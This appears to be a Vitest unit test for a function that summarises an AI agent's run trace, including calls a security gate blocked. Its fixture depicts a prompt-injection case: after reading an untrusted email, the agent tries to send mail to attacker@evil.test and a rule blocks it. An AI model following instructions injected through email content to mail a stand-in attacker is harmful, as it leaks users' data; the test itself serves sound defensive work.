import { describe, expect, it } from "vitest";
import { describeRun } from "./Runner";
import type { TraceEvent } from "@/lib/agent/types";

const item = (id: string) => ({ id, role: "tool" as const, content: "x", source: { kind: "tool" as const, ref: "r" }, trust: "untrusted" as const });

describe("describeRun", () => {
  it("lists executed calls and what the gate stopped, in plain words", () => {
    const trace: TraceEvent[] = [
      { type: "tool_call", call: { id: "1", name: "read_email", args: { id: "e1" } } },
      { type: "tool_result", callId: "1", item: item("c2") },
      { type: "tool_call", call: { id: "2", name: "send_email", args: { to: "attacker@evil.test" } } },
      { type: "blocked", call: { id: "2", name: "send_email", args: { to: "attacker@evil.test" } }, decision: { action: "block", rule_id: "R1_untrusted_recipient", reason: "Came from untrusted content." } },
    ];
    const r = describeRun(trace);
    expect(r.did).toEqual(["read email e1"]);
    expect(r.stopped[0]).toContain("Blocked: sent an email to attacker@evil.test (R1_untrusted_recipient)");
  });
});
